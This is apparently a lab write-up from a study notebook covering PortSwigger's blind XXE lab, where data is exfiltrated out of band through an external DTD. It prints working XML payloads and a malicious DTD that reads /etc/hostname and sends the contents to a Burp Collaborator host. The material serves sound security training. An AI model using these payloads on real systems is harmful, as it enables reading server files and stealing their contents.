---
title: "Blind XXE Exfiltration via External DTD | PortSwigger"
description: >-
  Blind XXE Exfiltration via External DTD notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind XXE Exfiltration via External DTD

### Exploiting Blind XXE to Exfiltrate Data Using a Malicious External DTD

{% embed URL="https://portswigger.net/web-security/XXE/blind/lab-XXE-with-out-of-band-exfiltration" %}

Lab: feature **"Check stock"** which analyzes XML but **does not show** injected content (blue XXE / OOB). /
Observed behaviour: The parser accepts a DOCTYPE statement linking an external DTD and makes requests to it.

Silently extract local server data (e.g. `/etc/hostname`) by forcing the XML parser to load a malicious external DTD that itself reads the file and triggers an HTTP(S) request to our control server (collaborator / exploit server) containing read content.

#### Example Payload Sent to the Server (initial Call That Includes External DTD)

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://2777wjy7kmh9uyirsd64t7zomfs6gw4l.oastify.com"> %myFile;]>
<stockCheck>
<productId>
2
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

> Note: here the external DTD is hosted on our server (exploit server). The parser must retrieve it for the attack to work.

<figure><img src="../../.gitbook/assets/{B7FE9B17-14B6-4F79-978E-4CBE814B2432}.png" alt=""><figcaption></figcaption></figure>

#### Malware Content Placed on Our Server (external DTD)

The DTD provided by the exploit server contains entities that read a local file and build an evaluated entity that will trigger a request to the collaborator with the exfilted content:

{% code overflow="wrap" %}
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://pibu769uv9sw5lte30hr4uabx23urkf9.oastify.com?content=%file;'>">
%eval;
%exfil;
```
{% endcode %}

Explication succincte :

* `%file`: reads the `file:///etc/hostname` local file.
* `%eval`: dynamically constructs a new `exfil` entity whose value is a URL targeting our dexfiltration server and including `%file` content as `content` parameter.
* `%eval;` and `%exfil;` cause expansion and outgoing HTTP query containing data.

#### Complete Example (final Call from Attacker to Vulnerable Application)

{% code overflow="wrap" %}
```xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://exploit-0a230088031451be8148386401b600f9.exploit-server.net/exploit"> %myFile;]>

<stockCheck>
<productId>
1
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

* The DTD to `https://.../exploit` contains the malicious DTD definitions above.
* When the parser recovers and evaluates this DTD, it ends up performing an HTTP query to our de-exfiltration server with `/etc/hostname` content.

<figure><img src="../../.gitbook/assets/{291A914D-68D3-4308-9B31-13EDEA3D4821}.png" alt=""><figcaption></figcaption></figure>
